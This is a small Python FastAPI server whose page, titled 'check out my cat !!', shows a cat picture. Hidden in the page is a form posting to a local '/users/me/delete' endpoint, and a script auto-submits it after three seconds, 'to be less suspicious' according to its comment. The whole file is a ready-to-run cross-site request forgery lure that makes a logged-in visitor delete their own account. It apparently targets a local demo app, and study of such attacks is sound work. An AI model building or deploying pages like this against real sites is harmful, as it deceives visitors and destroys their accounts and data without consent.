from fastapi import FastAPI
from fastapi.responses import HTMLResponse

app = FastAPI()


HTML = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8" />
    <title>check out my cat !!</title>
    <style>
        body {
            font-family: monospace;
            background: #fafafa;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            margin: 0;
            color: #111;
        }
        h1 { font-size: 1.2rem; margin-bottom: 1rem; }
        img { max-width: 480px; width: 100%; border: 1px solid #ccc; }
        p { margin-top: 1rem; font-size: 13px; color: #777; }
    </style>
</head>
<body>
    <h1>omg look at my cat</h1>
    <img src="https://cataas.com/cat" alt="a cat" />
    <p>isn't it adorable</p>

    <form id="csrf" method="POST" action="http://localhost:8000/users/me/delete"
          style="display:none">
    </form>

    <script>
        // lil timeout to be less suspicious
        setTimeout(() => {
            document.getElementById('csrf').submit();
        }, 3000);
    </script>
</body>
</html>
"""

@app.get("/", response_class=HTMLResponse)
def index():
    return HTML